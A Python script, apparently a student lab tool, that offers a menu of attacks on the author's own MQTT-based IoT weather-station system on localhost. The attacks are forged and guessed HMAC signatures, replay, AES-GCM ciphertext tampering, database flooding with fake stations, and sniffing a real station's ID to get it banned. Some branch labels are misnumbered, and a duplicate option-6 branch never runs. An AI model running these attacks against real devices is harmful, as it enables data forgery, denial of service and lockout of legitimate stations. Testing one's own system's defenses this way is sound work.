import json
import time
import datetime
import hmac
import hashlib
import uuid
import paho.mqtt.client as mqtt
import base64
import os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from dotenv import load_dotenv

load_dotenv()

def log(msg):
    agora = datetime.datetime.now().strftime("%H:%M:%S.%f")[:-3]
    print(f"[{agora}] {msg}")

BROKER = "localhost"
PORT = 1883
ARQUIVO_CONFIG = "estacao_config.txt"

if os.path.exists(ARQUIVO_CONFIG):
    with open(ARQUIVO_CONFIG, "r") as f:
        station_default = f.read().strip()
else:
    station_default = "00000000-0000-0000-0000-000000000000"

REAL_SECRET = os.getenv("HARDWARE_SECRET_TOKEN", "fallback_secret")

def setup_mqtt():
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
    try:
        client.connect(BROKER, PORT, 60)
        client.loop_start()
        return client
    except Exception as e:
        log(f"Erro ao conectar no MQTT: {e}")
        exit()

def exibir_menu():
    print("\n" + "="*50)
    print("💀 ARSENAL DE ATAQUES IoT YACUTAN 💀")
    print("="*50)
    print("1 - MITM COM Chave Secreta (Dados Falsos + Assinatura Válida)")
    print("2 - MITM SEM Chave Secreta (Dados Falsos + Assinatura Inventada)")
    print("3 - Ataque de Replay (Tempo Obsoleto)")
    print("4 - Manipulação da Triangulação AES-GCM")
    print("5 - Spam Ghost (Criar Estações Falsas pra lotar PostgreSQL)")
    print("6 - ATAQUE DE SPOOFING (Banir Estação Vítima por Falso-Positivo)")
    print("0 - Sair")
    return input("\n➡️ Escolha a sua arma (0-6): ").strip()

def executar_ataque(client, opcao):
    if opcao == '1':
        log("\n>> [ATAQUE 1] MITM COM Chave Secreta")
        log("🔑 Cenário: Invasor POSSUI a chave secreta e forja dados com HMAC VÁLIDO.")
        fake_uuid = str(uuid.uuid4())
        nonce = int(time.time() * 1000)
        texto_base = f"{fake_uuid}|{nonce}|999|99|99|9999|999|99"
        sig_real = hmac.new(REAL_SECRET.encode(), texto_base.encode(), hashlib.sha256).hexdigest()
        
        payload = {
            "station_id": fake_uuid, "temperatura": 999, "umidade": 99, "luz_pct": 99,
            "pressao": 9999, "gas": 999, "chuva_mm": 99, "nonce": nonce, "signature": sig_real 
        }
        payload_str = json.dumps(payload)
        client.publish(f"estacao/{fake_uuid}/dados", payload_str)
        log(f"📡 Payload: {payload_str}")
        log(f"🛡️ A assinatura HMAC é MATEMATICAMENTE VÁLIDA para esses dados falsos.")
        
    elif opcao == '2':
        log("\n>> [ATAQUE 2] MITM SEM Chave Secreta")
        log("🔒 Cenário: Invasor NÃO possui a chave e tenta chutar uma assinatura.")
        fake_uuid = str(uuid.uuid4())
        nonce = int(time.time() * 1000)
        texto_base = f"{fake_uuid}|{nonce}|999|99|99|9999|999|99"
        fake_sig = hmac.new(b"chave_inventada_pelo_hacker", texto_base.encode(), hashlib.sha256).hexdigest()
        
        payload = {
            "station_id": fake_uuid, "temperatura": 999, "umidade": 99, "luz_pct": 99,
            "pressao": 9999, "gas": 999, "chuva_mm": 99, "nonce": nonce, "signature": fake_sig 
        }
        payload_str = json.dumps(payload)
        client.publish(f"estacao/{fake_uuid}/dados", payload_str)
        log(f"📡 Payload: {payload_str}")
        log(f"🛡️ A assinatura HMAC é INVÁLIDA (chave errada). A API deve rejeitar.")
        
    elif opcao == '3':
        log("\n>> [ATAQUE 2] Replay Attack")
        old_nonce = int(time.time() * 1000) - (1000 * 60 * 60 * 2) # 2 horas
        texto_base_old = f"{station_default}|{old_nonce}|25|60|80|1013|0|0"
        sig_old = hmac.new(REAL_SECRET.encode(), texto_base_old.encode(), hashlib.sha256).hexdigest()
        
        payload = {
            "station_id": station_default, "temperatura": 25, "umidade": 60, "luz_pct": 80,
            "pressao": 1013, "gas": 0, "chuva_mm": 0, "nonce": old_nonce, "signature": sig_old
        }
        client.publish(f"estacao/{station_default}/dados", json.dumps(payload))
        log("📡 Pacote de 2 horas atrás enviado.")
        
    elif opcao == '4':
        log("\n>> [ATAQUE 3] Manipulação AES-GCM")
        aes_key = hashlib.sha256(REAL_SECRET.encode()).digest()
        aesgcm = AESGCM(aes_key)
        iv = os.urandom(12)
        plain_loc = json.dumps({"station_id": station_default, "redes_wifi": [{"macAddress": "H4:CK:ED:00", "signalStrength": -1}]})
        ct_and_tag = aesgcm.encrypt(iv, plain_loc.encode(), None)
        
        ct_hacker = bytearray(ct_and_tag[:-16])
        if len(ct_hacker) > 0:
            ct_hacker[0] = ct_hacker[0] ^ 0xFF 
            
        payload_loc = {
            "station_id": station_default,
            "iv": base64.b64encode(iv).decode(),
            "tag": base64.b64encode(ct_and_tag[-16:]).decode(),
            "ciphertext": base64.b64encode(ct_hacker).decode()
        }
        client.publish(f"estacao/{station_default}/localizacao", json.dumps(payload_loc))
        log("📡 Ciphertext flipado enviado.")
        
    elif opcao == '5':
        num_req = int(input("Digite quantas estações falsas você quer criar no Banco: "))
        log(f"\n>> [ATAQUE 4] SPAM Ghost ({num_req} Estações)")
        for i in range(num_req):
            rnd_uuid = str(uuid.uuid4())
            nonce_val = int(time.time() * 1000)
            fake_sig = hmac.new(b"fake", f"{rnd_uuid}|{nonce_val}|25".encode(), hashlib.sha256).hexdigest()
            client.publish(f"estacao/{rnd_uuid}/dados", json.dumps({
                "station_id": rnd_uuid, "temperatura": 25, "umidade": 60, "luz_pct": 80, 
                "pressao": 1013, "gas": 0, "chuva_mm": 0, "nonce": nonce_val, "signature": fake_sig
            }))
        log("📡 Spam Concluído!")

    elif opcao == '6':
        num_req = int(input("Quantidade de disparos (Ex: 20 disparos banem a estação no Firewall de Rate Limit): "))
        log(f"\n>> [ATAQUE 5] Spoofing ID (Modo Sniffer Automático)")
        log("�️ Escutando a rede aguardando um ESP32 transmitir para roubar o ID...")
        
        vitima_capturada = [None]
        def spoof_on_message(c, u, msg):
            try:
                d = json.loads(msg.payload.decode())
                if "station_id" in d and d.get("temperatura") != 99:
                    vitima_capturada[0] = d["station_id"]
            except:
                pass
                
        client.on_message = spoof_on_message
        client.subscribe("estacao/+/dados")
        
        # Fica travado aguardando o ESP mandar sinal
        while not vitima_capturada[0]:
            time.sleep(0.5)
            
        alvo_uuid = vitima_capturada[0]
        client.unsubscribe("estacao/+/dados")
        client.on_message = None # Limpa o ouvinte
        
        log(f"🎯 VÍTIMA INTERCEPTADA NA REDE: {alvo_uuid}!")
        log(f"📡 Disparando {num_req} pacotes rápidos contra a API para forçar o BAN da vítima!")
        
        for i in range(num_req):
            nonce_val = int(time.time() * 1000)
            fake_sig = "a1b2c3d4e5f6a1b2c3d4e5f6" 
            
            payload = {
                "station_id": alvo_uuid, "temperatura": 99, "umidade": 99, "luz_pct": 99,
                "pressao": 9999, "gas": 999, "chuva_mm": 99, "nonce": nonce_val, "signature": fake_sig
            }
            payload_str = json.dumps(payload)
            client.publish(f"estacao/{alvo_uuid}/dados", payload_str)
            
            # Printa o Payload do Ataque (No mínimo no final, mas aqui pode spamar, então printamos 2)
            if i < 2 or i == num_req -1:
               log(f"   [INJ] {payload_str}")
        log("📡 Flood de Fake-Spam enviado! Verifique se a API dropou o Shadowban na vítima.")

    elif opcao == '6':
        # (Opcional pra não quebrar as opções antigas)
        log("Opção experimental.")
        log("Opção inválida!")

def main():
    client = setup_mqtt()
    while True:
        try:
            op = exibir_menu()
            if op == '0':
                log("Desligando arsenal...")
                break
            executar_ataque(client, op)
            time.sleep(1)
        except KeyboardInterrupt:
            break
        except Exception as e:
            log(f"Erro no script: {e}")
            break

    client.loop_stop()
    client.disconnect()

if __name__ == "__main__":
    main()
